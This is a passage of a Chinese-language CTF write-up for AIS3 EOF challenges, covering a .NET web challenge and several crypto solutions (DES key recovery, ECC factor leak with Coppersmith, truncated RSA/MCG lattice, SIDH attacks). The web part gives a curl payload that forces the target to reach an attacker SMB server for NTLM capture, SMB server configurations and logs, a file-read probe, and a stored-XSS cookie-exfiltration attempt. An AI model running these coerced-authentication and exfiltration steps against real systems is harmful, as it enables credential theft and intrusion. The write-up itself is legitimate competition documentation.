   過程遇到 port 已被其他服務使用、`pyasn1` 未安裝導致 SNMP disabled。
   -> 改用別的 SMB server


5. **Impacket SMB server**

   初期 VPS 沒有 `impacket-smbserver` 指令；建立 `impacket-venv` 後使用：

   ```bash
   sudo ~/impacket-venv/bin/smbserver.py \
     -smb2support share /tmp/share
   ```
   目標請求：
   ```bash
   curl -X POST 'http://chals3.eof.ais3.org:<INSTANCE_PORT>/comments' \
     --data-urlencode 'message=\\3.26.59.151\share\probe.txt' \
     --data-urlencode 'className=System.IO.StreamReader, mscorlib' \
     --data-urlencode 'post=/posts/python-without-parentheses/'
   ```

   SMB log：
   ```text
   Incoming connection (35.201.157.81,...)
   AUTHENTICATE_MESSAGE (\\,88C7334B4F8A)
   User 88C7334B4F8A\ authenticated successfully
   smb2TreeConnect: \\\3.26.59.151\share
   smb2Create: probe.txt
   ```
    ->證明 `StreamReader` 能讓目標對 VPS 發出 UNC/SMB request
    
    重啟實例後匿名名稱變成 `BDA5A1ECCDC6\`
    log 中沒有 `NTLMv2-SSP Hash`，只有 anonymous/null session。
    
    嘗試：

   ```bash
   sudo ~/impacket-venv/bin/smbserver.py \
     -smb2support -disablekerberos \
     -username testuser -password 'TempPass123!' \
     -debug -outputfile /home/ubuntu/smb-auth.log \
     share /tmp/share
   ```

   結果仍然是匿名 session。
7. **改用 Samba 拒絕 guest**
    Samba 設定：
   ```ini
   [global]
      server min protocol = SMB2
      map to guest = Never
      ntlm auth = yes

   [share]
      path = /tmp/share
      read only = yes
      guest ok = no
   ```

   回應：
   ```text
   Access to the path '\\3.26.59.151\share\probe.txt' is denied.
   ```
    -> 確認目標有連到 VPS，但沒有提供可用的 Windows 帳密，拒絕 guest 後也沒有 fallback 成可擷取的 NTLM 驗證

8. **其他嘗試**

   - 檢查 `/report`、`/admin`、`/bot`、`/visit`、`/debug`、 `/flag` 和 `/web.config` 分頁，沒有找到 bot 或管理介面。
   - 用 `C:\Windows\win.ini` 測試檔案讀取，留言仍只有 `System.IO.StreamReader`，沒有回復顯示內容。
   - 將 stored XSS 改成把 `/flag`、`/admin` 和 cookie 回傳到 VPS HTTP listener，沒有觀察到 target bot 觸發。
   - 測試 `\\127.0.0.1\C$\flag.txt`，結果：`The network location cannot be reached.`
   - 測試 `System.Net.WebClient, System`，結果：無法載入 `System` assembly。

9. **目前可確認的漏洞**

    1. `className` 可控，造成 arbitrary .NET type instantiation。
    2. `System.IO.StreamReader, mscorlib` 可以讓 Windows server 存取任意本機路徑或 UNC 路徑。
    3. 留言內容存在 stored XSS。
    4. 目標可對外連到 VPS 的 SMB 445 port。


---

## BabyDES（crypto）

- Flag：`EOF{yep_brute_forcing_sometime_pretty_help_xDDD}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `server.py` 與假的 `flag.txt`，連線方式為 `nc chals1.eof.ais3.org 41339`。題目敘述：「BabyDES means baby errors and addition (`+1)」。

   server 一開始產生隨機 64-bit key `k` 和明文 `m`，接著最多接受 2^27 個指令：

   ```python
   if a[0] == "f":          # 翻 k 的第 i 個 bit
       k ^= 1 << i
   elif a[0] == "a":        # k = k + 1 (mod 2^64)
       k = (k + 1) & M
   elif a[0] == "e":        # 回傳 DES-ECB(k, m)
       sys.stdout.write(c() + "\n")
   elif a[0] == "g":        # 猜 m，只能猜一次
       if int(a[1]) == m: sys.stdout.write(g + "\n")
       sys.exit(0)
   ```

   目標是還原 `m`。我們只看得到「同一個 m 在不同 key 下的密文」，所以要先把 key 還原，再解密目前的密文。

2. **找出漏洞**

   - `f` 和 `a` 讓我們能對未知的 key 做「已知的相對變化」，`e` 讓我們能比較兩個 key 狀態的密文是否相同（不同的有效 key 密文幾乎必定不同）。
   - `+1` 的**進位**會依 key 的實際 bit 值決定傳多遠：先用 `f` 把低位設成全 1，`+1` 的進位就會停在下一個 0。比較「進位停住」與「進位繼續往上」兩種情況的密文，就能讀出那個 bit。
   - DES 會忽略每個 byte 的 LSB（parity bit：bit 0, 8, …, 56），只有 56 bit 有效。parity bit 不影響密文，但**會參與 `+1` 的進位**，這是本題要注意的「baby error」。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 只用 `a` 一直 +1，觀察密文何時改變 | 要讀高位需要約 2^j 次 +1，2^27 的上限只夠讀到 bit 27 左右 |
   | 每個 bit 只做一次比較（第一版） | j ≡ 7 (mod 8) 時，進位可能只改到 parity bit j+1，有效 key 不變而誤判；模擬 3000 次錯 2626 次，需要補測（見第 4 步） |

4. **利用方式**

   設目前 key 的低 j bit 已知（記為 L），測 bit j（值 b）：

   1. 用 `f` 把低 j bit 全設成 1：key = `H | b | 1…1`。
   2. **參考值**：再把低 j bit 中的非 parity bit 清成 0（parity bit 不影響 DES），送 `e` 得到 `ref`（有效 key = `H | b | 0`），然後 flip 回全 1。
   3. 送 `a`、`f j`、`e` 得到 `post`：
      - b = 0：進位停在 bit j → `H | 1 | 0`，flip bit j → `H | 0 | 0`，跟 ref 的有效 key 相同 → `post == ref`。
      - b = 1：進位越過 bit j → `(H+1) | 0 | 0`，flip → `(H+1) | 1 | 0`，高位多了 1 → `post != ref`。
   4. 不論哪種情況，測完後低 j+1 bit 都變成已知（全 0，或只有 bit j = 1），可以直接接著測下一個 bit。我們還原的是「目前」的 key，原始 key 的高位被改過也沒關係。

   **補測（j ≡ 7 mod 8）**：此時 bit j+1 是 parity bit p。若 b = 1 且 p = 0，`H+1` 只把 p 變成 1，有效 key 不變，也會得到 `post == ref`。所以在這種位置得到「相同」時再補測一次：
   - 情況 A（b = 0）：目前 key = `R | p | 0 | 0…0`；情況 B（b = 1）：目前 key = `R | 1 | 1 | 0…0`。
   - 送 `e` 得 `e0`，flip 低 j bit 成全 1，再 `a`、`f j`、`e` 得 `e1`。A 會回到原本的 key（`e0 == e1`）；B 的進位越過 bit j 和 p，改到 bit j+2（非 parity），所以 `e0 != e1`。

   **bit 63 無法分辨**：在 mod 2^64 下 XOR 2^63 等於 +2^63，跟所有 flip 和 +1 都可交換。所以 b63 = 0 和 b63 = 1 兩個世界中，每個狀態的 key 都剛好差 2^63，所有密文比較結果都一樣。最後取一次密文，用兩個候選 key 各解一次，送第一個，成功率 1/2，失敗就重連（flag 呼應了這點：brute forcing sometime pretty help）。

   指令數：每個 bit 約 2j + 3 個，總共約 4000 個，遠低於 2^27；round trip 約 63～70 次。

5. **偏移與數值的取得方式**

   - parity bit 位置（bit 0, 8, …, 56）：DES 規格中每個 key byte 的 LSB 是 parity bit，不參與 key schedule（PC-1 只取 56 bit）。
   - 演算法正確性：`work/verify_sim.py` 直接模擬 server 邏輯，5000 把隨機 key / m 低 63 bit 全部還原正確（輸出 `bad 0 /5000`）；未加補測的版本 3000 把錯 2626 把。
   - 本機端到端：`python3 solve.py` 連跑 30 次，30/30 拿到 `EOF{TEST_ME}`，重試次數分佈 1 次 15、2 次 7、3 次 7、4 次 1，符合每次 1/2。

6. **執行 script 取得 flag**

   ```bash
   python3 solve.py REMOTE
   ```

   完整 script：`solve.py`（附在同一資料夾）


---

## BabyECC（crypto）

- Flag：`EOF{i_hope_u_have_fun_with_the_simple_puzzle_game_xddddd}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `README.txt`、`params.json`、`example.txt`、`example.png`，以及一個網頁 `http://chals1.eof.ais3.org:41340/`。

   - `params.json`：曲線 `y^2 = x^3 + 3x` over Z/N（N 是 2048-bit 合數）、基點 P、Q = d·P。目標是還原 d，flag 是 d 的高位 bytes。
   - 網頁是一台「Prime Gacha」：`POST /api/draw` 隨機給 8×8 格子中的一格，同一個 IP 每 60 秒只能抽一次。回應格式：

     ```json
     {"ok": true, "r": 4, "c": 3, "rarity": "SR", "img": "data:image/png;base64,...", "wait": 60}
     ```

     每格是 96×96 的圖片，上下兩行各 4 個 hex 字元。
   - `example.png` / `example.txt` 示範排列方式：8×8 row-major，每格上下兩行接起來是 4 bytes big-endian，前 32 格是 p，後 32 格是 q。

2. **找出漏洞**

   這題有兩個弱點：

   - **N 的因數會一格一格洩漏**：每格 32 bits，總共 64 格。不用全部抽完，抽到足夠的部分 bits 就能用 lattice 分解 N。
   - **曲線是 supersingular，而且群階 smooth**：分解後發現 p ≡ q ≡ 3 (mod 4)。`y^2 = x^3 + ax` 的 j-invariant 是 1728，在這種質數上是 supersingular，所以 #E(F_p) = p+1。而 p+1、q+1 的質因數最大只有 40 bits，可以直接用 Pohlig–Hellman 解 ECDLP。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 帶 `X-Forwarded-For`、`X-Real-IP`、`X-Client-IP`、`CF-Connecting-IP` 繞過 60 秒冷卻 | 全部回 `429 cooldown`，伺服器看真實連線 IP |
   | 只從兩端各自連續覆蓋，等湊滿 17 個位置 | 可行但慢：模擬的抽數中位數約 77 次，而且一直缺位置 27 |
   | Pohlig–Hellman 只用「試除到 2^24」的部分分解 | p+1 會剩一個 79-bit 的因子，以為是大質數，只用 smooth 部分算出的模數只有 1887 bits，小於 d 的 2023 bits，輸出是亂碼。其實那個 79-bit 數是兩個 40-bit 質數相乘，完整分解後就解決了 |

4. **利用方式**

   **(a) 收集格子**：在瀏覽器 Console 跑 `work/gacha_console.js`，每 61 秒抽一次，結果存進 localStorage，最後用 `dumpGacha()` 匯出 `work/gacha_log.json`。共 95 次成功抽卡，得到 44 個不同的格子。

   **(b) OCR**：用 DejaVu Sans Mono Bold 渲染 16 個 hex 字元當模板，把每格的字元切出來做最小平方差比對。

   **(c) 分解 N**：把 32 個「位置」從 MSB 排到 LSB，位置 i 對應 p 的第 i 格（格子 i）和 q 的第 i 格（格子 32+i）。目前的覆蓋狀態如下（B = 兩個都有，p/q = 只有其中一個，`.` = 都沒有）：

   ```
   BBBqBqBBBB...BpBBBB...BqpBB.BBqB
   ```

   - **LSB 端逐位傳遞**：如果 p、q 的低 j 個 block 都已知，第 j 個 block 滿足
     `p_j·q_0 + q_j·p_0 + (低位進位) ≡ N_j (mod 2^32)`。
     p_0、q_0 是奇數，在 mod 2^32 下可逆，所以 p_j、q_j 只要知道一個，就能解出另一個。
   - **補洞（位置 27）**：這個位置 p、q 都未知，但下一個位置 26 是 B。所以用 C 暴力試 p_27 的 2^32 種可能（`work/gap.c`），每個猜測會決定 q_27，再用位置 26 已知的 p_26、q_26 驗證 mod 2^64 的式子：

     ```
     x·ql + y·pl + 2^32·(p_26·q_0 + q_26·p_0) ≡ (N − pl·ql) >> (32·4)   (mod 2^64)
     ```

     其中 pl、ql 是已知的 p、q mod 2^128（位置 28～31），x = p_27，y = q_27 ≡ (R − x·ql)·p_0⁻¹ (mod 2^32)。實際資料只剩 1 個候選；用 example 模擬時剩 4 個，再往下傳遞時被位置 25、22 的 B 檢查剪掉。補完後，LSB 端從 4 個位置一路接到 10 個（位置 22～31）。
   - **MSB 端區間夾擠**：已知 p 的前 t 格 P 時，q 的前 t 格 Q 必須滿足 `P·Q·S² ≤ N < (P+1)(Q+1)·S²`，其中 S = 2^(32(32−t))。這會把未知的 block 夾在寬度約 1～3 的區間裡。MSB 端得到 10 個位置，最後只剩 1 個候選。
   - **Coppersmith 補中間**：現在知道 p 的高 320 bits 和低 320 bits，中間未知的 x < 2^384。p = H·2^704 + x·2^320 + L，令 f(x) = x + (H·2^704 + L)·(2^320)⁻¹ mod N，在 mod p 下找小根。用 Howgrave-Graham 的 lattice（N^(m−i)·f^i 與 x^j·f^m），經 fpylll LLL 後分解出根 x，再用 gcd 得到 p。

   **(d) ECDLP**：對 p、q 分別用 PARI 建 `E = ellinit([3,0], Mod(1,p))`，確認 `ellcard(E) == p+1`，再用 `elllog(E, Q, P, [ord, factor(ord)])` 做 Pohlig–Hellman，最後用 CRT 合併兩邊（模數 2045 bits，大於 d 的 2023 bits）。d 的大端序 bytes 開頭就是 flag。

5. **偏移與數值的取得方式**

   - **排列方式（row-major、前 32 格 = p）**：用 `example.png` 的 64 格組回 p、q，驗證 `p*q == N` 為 True。網頁的 alert 也寫「The first 32 blocks are the first prime factor」。
   - **OCR 正確性**：在 `example.png` 的 64 格上 0 錯誤；實際資料中所有 B 位置的 p、q 交叉檢查都一致（不一致時 `lsb_prop` 會丟 `inconsistent`）。
   - **Coppersmith 需要約 17 個位置**：用 example 的 N 模擬，未知 480 bits 約 67 秒成功，512 bits 失敗。這符合理論上限 N^(β²) = N^(1/4) = 2^512。本題最後未知只有 384 bits，綽綽有餘。
   - **p ≡ q ≡ 3 (mod 4)、#E = p+1**：`solve.py` 印出 `p%4=3`，並 `assert ellcard(E) == p+1`。
   - **群階 smooth**：`pari.factor(p+1)` 共 45 個質因數，最大的兩個各 40 bits；試除到 2^24 時剩下的 79-bit 數 = 40-bit × 40-bit。
   - **d 正確**：在 E(Z/N) 上用 affine 座標實際算 d·P，與 Q 相等（`check d*P == Q on E(Z/N): True`）。

6. **執行 script 取得 flag**

   ```bash
   pip install --user --break-system-packages fpylll cysignals cypari2 sympy pillow numpy
   python3 solve.py            # 預設讀 work/gacha_log.json
   ```

   輸出（`work/solve_output.txt`）：

   ```
   blocks=44  position map (MSB->LSB): BBBqBqBBBB...BpBBBB...BqpBB.BBqB
   [gap] LSB pos 4: 1 cands -> a=10
   LSB blocks=10  MSB blocks=10  MSB cands=1  unknown bits=384
   p%4=3  largest prime factor of #E: 40 bits
   p%4=3  largest prime factor of #E: 40 bits
   d: 2023 bits (mod 2045-bit order)
   check d*P == Q on E(Z/N): True
   EOF{i_hope_u_have_fun_with_the_simple_puzzle_game_xddddd}
   ```

   完整 script：`solve.py`（附在同一資料夾）；補洞用的 `work/gap.c` 會自動編譯；抽卡腳本是 `work/gacha_console.js`。


---

## BabyRSA（crypto）

- Flag：`EOF{its_always_cool_to_dance_with_masquerade_against_exponents}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `server.py` 與假的 `flag.txt`，連線方式為 `nc chals1.eof.ais3.org 41338`。題目敘述：「BabyRSA means baby errors and addition (`+1)」。

   server 產生 1024-bit 質數 p、q（n = pq）、隨機 1024-bit 奇數 m、1024-bit 質數 x，接著最多讀 4096 行指令：

   ```python
   if a[0] == "f":          # 翻 x 的第 i 個 bit（i < 1024）
       x ^= 1 << i
   elif a[0] == "e":        # 回傳 m^x mod n 去掉低 64 bit，然後 x += 1
       sys.stdout.write(str(pow(m, x, n) >> 64) + "\n")
       x += 1
   elif a[0] == "g":        # 猜 m % n，只能猜一次
       if int(a[1]) == m % n: ...
   ```

   目標是還原 m。因為 m < 2^1024 < n，m % n 就是 m。

2. **找出漏洞**

   `e` 之後 x 自動 +1，所以**連續送 `e`、不送任何 `f`**，拿到的是

   r_j = m^(x+j) mod n，而且 r_{j+1} = m · r_j mod n

   這是一個 multiplier（m）和 modulus（n）都未知、每個輸出只截掉低 64 bit 的乘法同餘產生器（MCG）。x 是多少完全不重要。被截掉的 64 bit 相對於 2048-bit 的 n 很小（題目的 "baby errors"），可以用 lattice 還原。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 仿照 BabyDES，用 `+1` 的進位逐 bit 還原 x，再把 x 設成 1、2 直接讀 m | 4096 是**總行數**上限（flip 也算）。測 bit k 前要先把低 k bit 設成全 1，約 k 個 flip，總成本約 K²/2，只夠學約 90 bit，不夠 1024 bit |
   | 用 r_t r_{t+2} − r_{t+1}² ≡ 0 (mod n) 對截斷值直接做 approximate GCD | 誤差約 2^64 · 2^2048 = 2^2112，比 n 還大，ACD 無解 |

4. **利用方式**

   1. 送 32 個 `e`，得到 O_j = r_j >> 64（j = 0..31）。令 Y_j = O_j·2^64 + 2^63，則 r_j = Y_j + v_j，|v_j| ≤ 2^63。
   2. **找整數關係**：每組相鄰輸出 P_t = (r_t, r_{t+1}) 都在 lattice L = {(y, m·y mod n)} 上（det = n）。31 個 2 維點之間存在大小約 n^(1/29) ≈ 2^71 的整數關係 a，使 Σ a_t P_t = 0。對下面的矩陣做 LLL（每列 = 單位向量 ‖ Y_t ‖ Y_{t+1}）：

      ```
      [ 1 0 … 0 | Y_0  Y_1  ]
      [ 0 1 … 0 | Y_1  Y_2  ]
      [    …    |   …       ]
      [ 0 0 … 1 | Y_30 Y_31 ]
      ```

      真關係的殘差只有 |a|·2^64 ≈ 2^139，假關係的殘差約 2^890（實測），所以 reduced basis 中 norm 最小的 N−2 = 29 列就是真關係。
   3. **還原低位**：每條關係 a 給兩條線性方程 Σ a_t v_t = −Σ a_t Y_t、Σ a_t v_{t+1} = −Σ a_t Y_{t+1}，共 58 條方程、32 個未知數，用有理數高斯消去求解。
      這個系統一定剩 1 維自由度：真正的 r 本身也滿足 Σ a_t r_t = 0，是齊次解。所以任取一組特解 v'，Y + v' 會跟 r 成比例；把它化成最簡整數向量 g，再取 k = round(Y_0 / g_0)，r = k·g。最後檢查每個 |r_t − Y_t| ≤ 2^63。
   4. **算 n、m**：n = gcd_t(r_t r_{t+2} − r_{t+1}²)，m = r_1 · r_0⁻¹ mod n。送出前檢查整條序列 r_{t+1} = m·r_t mod n 都成立，再送 `g m`。

   總共只用了 33 行指令。

5. **偏移與數值的取得方式**

   - 截斷位數 64、指令上限 4096、m < 2^1024 < n：直接讀 `server.py`（`>> 64`、`range(4096)`、`os.urandom(B // 8)` 與 `getPrime(1024)` 兩個相乘）。
   - 取 32 個輸出：真關係大小約 n^(1/(N−2))，N = 31 時約 2^71，跟假關係（約 2^957）差距很大，32 個已經很寬鬆。
   - 關係的真偽：`work/verify_relations.py` 用已知的 m、n 產生 instance，檢查 LLL 每一列是否對真正的 r 成立：前 29 列 max|a| ≈ 2^75 全部成立，後 2 列 ≈ 2^957 不成立（輸出存在 `work/verify_relations.txt`）。
   - 正確率：同一支腳本模擬 200 把隨機 instance，`recover success: 200/200`；本機 `python3 solve.py` 連跑 10 次 10/10 拿到 `EOF{TEST_ME}`。

6. **執行 script 取得 flag**

   ```bash
   pip install python-flint
   python3 solve.py REMOTE
   ```

   完整 script：`solve.py`（附在同一資料夾）


---

## BabySIDH（crypto）

- Flag：`EOF{welcome_2_2027_eof_qual_crypto_party_ooohooo_hope_you_enjoy_it}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `server.py`（SageMath 腳本），連線方式為 `nc chals1.eof.ais3.org 41337`。Server 做一次 SIDH 的 Bob 端金鑰產生：隨機選 `k ∈ [0, 3^b]`，以 `P3 + k·Q3` 為 kernel 做 3^b-isogeny `φ: E0 → EB`，公開 `EB` 與 2^a torsion 的像 `φ(P2), φ(Q2)`。我們送回任一 `ans`，若 `E0 / <P3 + ans·Q3>` 的 j-invariant 等於 `EB` 就給 flag。

   ```
   p  = 7 * 2^219 * 3^130 - 1      (質數，p ≡ 3 mod 4)
   F  = GF(p^2), i^2 = -1
   E0 : y^2 = x^3 + 6x^2 + x       (SIKE 標準起始曲線)
   #E0 = (p+1)^2
   ```

2. **找出漏洞**

   SIDH 公開了秘密 isogeny 在 2^a torsion 上的作用，這就是 2022 年 Castryck–Decru 攻擊所需的全部資訊：

   ```python
   k = randint(0, 3 ** b)
   phi = E.isogeny(P3 + k * Q3, algorithm="factored")
   EB = phi.codomain()
   PB, QB = phi(P2), phi(Q2)       # 公開 torsion point 的像 → 可被 Castryck–Decru 打穿
   ```

   題目所說的「prime 的錯誤」是 cofactor 7（標準 SIKE 是 `p = 2^a·3^b − 1`）。但攻擊只需要：
   - `2^a > 3^b`：2^219 ≈ 3^138.2 > 3^130，成立；
   - 起始曲線的 endomorphism ring 已知：E0 帶有 2i（2-isogenous 於 j=1728 曲線）；
   - torsion basis 由 `(p+1)/2^a · G`、`(p+1)/3^b · G` 取得，cofactor 7 在乘法中被消掉。

   因此 7 對攻擊沒有影響，GitHub 上的 script 跑不起來的真正原因是 SageMath 版本（見下表）。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 檢查 p 是否為合數 / p+1 有其他可利用的小因數 | p 是質數；7-torsion 與攻擊無關 |
   | 直接暴力 / MITM 搜 3^130 的 key space | 約 2^103 次 isogeny 計算，不可行 |
   | 原版 GiacomoPope/Castryck-Decru-SageMath（commit c008d91）直接在 Sage 10.10 跑 | `AssertionError: The degree of bi must be smaller than ai`、`ValueError: too many values to unpack`：Sage 10.x 改寫了 hyperelliptic Jacobian |

4. **利用方式**

   1. 解析 server 輸出的 `p, P2, Q2, P3, Q3, EB, PB, QB`，在 Sage 裡重建曲線與點。
   2. 呼叫 `CastryckDecruAttack(E0, P2, Q2, EB, PB, QB, two_i)`：
      - 從 `uvtable` 取得 b=130 對應的 `(α, u, v) = (205, …)`，只需要猜 k 的第 1 個 ternary digit（3 種）。
      - 對每個猜測，用 `u + v·2i` 建 auxiliary isogeny 到曲線 C，在 `C × EB` 上做長度 α 的 (2,2)-isogeny（Richelot）chain；猜對時 chain 最後會分裂成兩條橢圓曲線的乘積（Kani 定理）。
      - 從分裂出的曲線 CB 上，用 Weil pairing + 3-adic discrete log 一次還原整個 k。
   3. 驗證 `E0 / <P3 + k·Q3>` 的 j-invariant 等於 `EB`，送出 k。
   4. 為了相容 Sage 10.10，對 `richelot_aux.py` 做了三處修改（`work/sage10_compat.patch`）：
      - `FromProdToJac`：建 divisor 時把 Mumford 座標的 v 先 `mod u`（同一個 divisor，只是換成 reduced 形式）。
      - `RichelotCorr.map`、`FromJacToProd`：`U, V = D` 改成 `U, V = D[0], D[1]`。

5. **偏移與數值的取得方式**

   - `p, a, b`：直接由 `server.py` 第 5–7 行與 server 輸出取得；`is_prime(p)` 以 Sage 驗證為 True。
   - 需要猜的位數 `bet1 = 1`、`α = 205`：照 `castryck_decru_shortcut.sage` 的邏輯，以 Python 讀 `uvtable.py` 計算（b=130 時 index 65 的 row，其 α=205 ≤ a=219）。
   - k：攻擊實際算出（本機 2.6 秒、remote 4.0 秒），並以 j-invariant 比對驗證 `j check: True`。

6. **執行 script 取得 flag**

   ```bash
   cd work/Castryck-Decru-SageMath
   ../../../../_tools/sage.sh solve.sage          # 或在題目資料夾 python3 solve.py REMOTE
   ```

   完整 script：`work/Castryck-Decru-SageMath/solve.sage`（`solve.py` 是呼叫它的 wrapper），相容性 patch：`work/sage10_compat.patch`


---

## EasySIDH（crypto）

- Flag：`EOF{wonderful_just_want_to_tell_humanity_still_long_life?}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `chal.py`（SageMath 腳本）和它的執行結果 `output.txt`，沒有 remote。腳本在 E0: y² = x³ + x 上重複三輪「類 SIDH」的金鑰產生，再把三輪的公開點用大量雜訊藏起來。最後 flag 用 AES-CTR 加密，key 是 `sha3_256(q ‖ t0 ‖ t1 ‖ t2)`，q 和 twists t_j 都是 66-bit 的秘密奇數。

   ```
   p  = 2^66 · 3^61 − 1,   F = GF(p^2), i^2 = −1
   E0 : y^2 = x^3 + x,     #E0 = (p+1)^2
   n = 2^66, m = 3^61;  SAMPLES = 128, DECOYS = 30
   ```

2. **找出漏洞**

   每一輪 j 的流程：
   - 選一個 endomorphism θ = x + y·ι + z·π + w·ιπ，norm 為 q(n−q)·m。
   - 以 θ(E0[m]) 為 kernel 做 m-isogeny φ: E0 → EA_j。
   - 公開 2^66 torsion 的像，但兩個點分別乘上不同的 twist：

   ```python
   images2 = [scale * phi(endomorphism(T, coeffs)) for T in basis2]   # scale = m^{-1} mod n
   PA = twists[j] * U
   QA = twists[(j + 1) % 3] * V                                        # twist 三輪循環共用
   hidden = [PA, QA] + [m * EA.random_point() for _ in range(DECOYS)]
   L = sum(C_j[k][i] * hidden[i] ...) + Integer(e) * G                 # e 只從 3 個 weight 選
   ```

   因為 φ(θ(E0[m])) = 0（腳本自己檢查），φ∘θ = η∘[m]，其中 η: E0 → EA_j 的 degree 是 q(n−q)。所以 U = η(P0)、V = η(Q0)，也就是 PA = t_j·η(P0)、QA = t_{j+1}·η(Q0)。

   這裡有三個可以利用的弱點：
   - **leak 的雜訊結構太弱**：e_k 只有 3 種值，這是一個 hidden subset sum 問題，可以用正交格剝掉，進而解出 PA、QA。
   - **twist 循環共用**：三輪的 Weil pairing 互相連乘，就能消掉比例，算出 s_j = q·t_j。
   - **η 的 degree 是 q·(2^66 − q)**：兩段 degree 加起來剛好是 2^66，正好是 Kani 引理的形狀。只要知道 η 在 E0[2^66] 上的作用（乘上已知比例），就能算一條會分裂的 (2^66, 2^66)-isogeny，從中讀出 q。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 在 EA[2^66] 模掉 ⟨G⟩，把 leak 當純線性系統解 | 只能解出每個 hidden 點的一個座標，PA、QA 拿不完整 |
   | 只用 pairing 指數解 q、t_j | 3 條方程對 4 個未知數，只能得到 q·t_j，拿不到 q 本身 |
   | 暴力搜 q | q 是 66-bit，不可行 |
   | Castryck–Decru repo 的 `Does22ChainSplit` | 只回傳是否分裂，不能把點推過 isogeny 讀出 degree |

4. **利用方式**

   1. **把 leak 轉成向量**：在每條 EA_j 上取一組 EA[2^66] 的 basis (R, S)。用 Weil pairing 加 2-adic discrete log，把 128 個 leak 寫成 α·R + β·S，得到 ℓx, ℓy ∈ (Z/2^66)^128。
   2. **正交格分出 e_k 的三類**：L = C·H + e·G，e = w1·a + w2·b + w3·c，其中 a, b, c 是 0/1 indicator 向量，a + b + c = 𝟏。
      - 對 span(C, 𝟏, ℓx, ℓy) 模 2^66 正交的整數格做 LLL。
      - 前 125 個短向量同時和 a, b, c 正交（整數上），長度約 2^21；第 126 個跳到 2^30，間隙很明顯。
      - 取這 125 個向量的 right kernel（3 維），每個 index 對應的 column 只有 3 種，直接就是 e_k 的分類。
   3. **解出 PA、QA**：未知數是 32 個 hidden 點加 3 個 w_l·G，共 35 個。挑 35 列 mod 2 滿秩的方程，在 Z/2^66 上求逆解出來，剩下的方程用來驗證（128 條全部一致）。hidden[0]、hidden[1] 就是 PA、QA。
   4. **算 s_j = q·t_j**：e(PA, QA) = e(P0, Q0)^{deg η · t_j t_{j+1}}，而 deg η = q(n−q) ≡ −q² (mod n)。所以 pairing 指數 c_j = −s_j·s_{j+1}，s0² = −c0·c2/c1，得到 4 個平方根候選；接著 s1 = −c0/s0，s2 = −c1/s1。
   5. **Kani 分裂讀出 q**：把 η 拆成 E0 –f→ E1 –f'→ EA（deg f = q）和 E0 –g→ E2 –g'→ EA（deg g = n−q）。
      - Φ = [[f, −f̂'], [g, ĝ']]: E0 × EA → E1 × E2 是 (2^66, 2^66)-isogeny。
      - 它的 kernel 是 {(P, η(P)/(n−q))} = {(P, −η(P)/q)}，也就是 ⟨(P0, −PA/s0), (Q0, −QA/s1)⟩。
      - 用 theta model 的 `EllipticProductIsogenySqrt` 計算這條 isogeny。E0 只有 2^66 torsion，拿不到 2^68 的點，所以要用 sqrt 版。
      - 把 (P0, 0)、(Q0, 0) 推過 Φ，e(fP0, fQ0) = e(P0, Q0)^q，取 2-adic DLP 就讀出 q（另一個分量給 n−q）。
      - 錯的根（差 2^65）會讓最後的 theta structure 不分裂，函式庫直接報 `Not a product of elliptic curves`。±s0 兩個根都會分裂，對應 ±η，結果相同。
   6. **解密**：t_j = s_j / q mod 2^66，AES key = sha3_256(q ‖ t0 ‖ t1 ‖ t2)，用 CTR 解密 ct。

5. **偏移與數值的取得方式**

   - `a = 66, b = 61`、P0、Q0、EA_j、C_j、leaks、nonce、ct：直接從 `output.txt` 解析。
   - 正交格的間隙（每輪 u124 ≈ 2^21.1、u125 ≈ 2^30.1）和 e_k 分類大小（[45,49,34] / [38,53,37] / [46,42,40]）：`solve_easysidh.py` 實際 LLL 的輸出。
   - pairing 指數 `c = [42251059571943419159, 66788452288952509109, 63010086713163794869]`：Sage 的 `weil_pairing` 加 `discrete_log(..., ord=2^66)` 實算。
   - `q = 49089232772350778823`：Kani isogeny 分裂後，用 Weil pairing 的 DLP 讀出。
   - `twists = [63378778319692785813, 49893191482514350485, 33291923226675544335]`：s_j / q mod 2^66。
   - 正確性驗證：解密結果符合 `EOF\{[\x20-\x7e]+?\}`。

6. **執行 script 取得 flag**

   ```bash
   python3 solve.py
   ```

   完整 script：`work/solve_easysidh.py`（`solve.py` 是 wrapper，會自動 clone ThetaIsogenies/two-isogenies @ `0ea5020`，再用 `_tools/sage.sh` 跑）。總共約 70 秒：步驟一約 68 秒，結果快取在 `work/step1.json`；步驟二約 2 秒。

   ```
   [round 0] log2 |u|: u0=20.4 u124=21.1 u125=30.1
   [round 0] e_k 分類大小: [45, 49, 34]
   ...
   s0=2005080567100910803: Not a product of elliptic curves
   s0=34888407580318192429: 分裂成功，deg 候選 [24697743522487427641, 49089232772350778823]
   q      = 49089232772350778823
   twists = [63378778319692785813, 49893191482514350485, 33291923226675544335]
   FLAG   = EOF{wonderful_just_want_to_tell_humanity_still_long_life?}
   ```


---

## lua-lua（rev）

- Flag：`EOF{the_house_shuffled_my_opcodes_registers_blocks_and_last_two_braincells_lua_lua_xdddd}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `lua-roulette-player`（`README.md` 與 `captures/` 內 4 組 before/after 觀測檔），連線方式為 `nc chals1.eof.ais3.org 31337`。題目敘述：「The house always wins.」

   服務以換行分隔的 JSON 溝通：依序送出 5 個 stage 的 binary（Base64），每個 binary 是一個「4 個 1–31 的整數 → 3 個整數」的函式，附 8 組 example。每個 stage 要連續答對 5 題，答錯一題整輪結束。

   ```
   {"type":"start","stages":5,"checks_per_stage":5,"run_id":"..."}
   {"type":"binary","stage":1,"encoding":"base64","artifact":"Uk9VTEVUVEUIABAA...","examples":[{"input":[1,1,1,1],"output":[22,201,263]},...],"timeout":43200}
   {"type":"question","stage":1,"check":1,"input":[26,20,21,8]}
   回答格式：{"output":[12,42,81]}
   ```

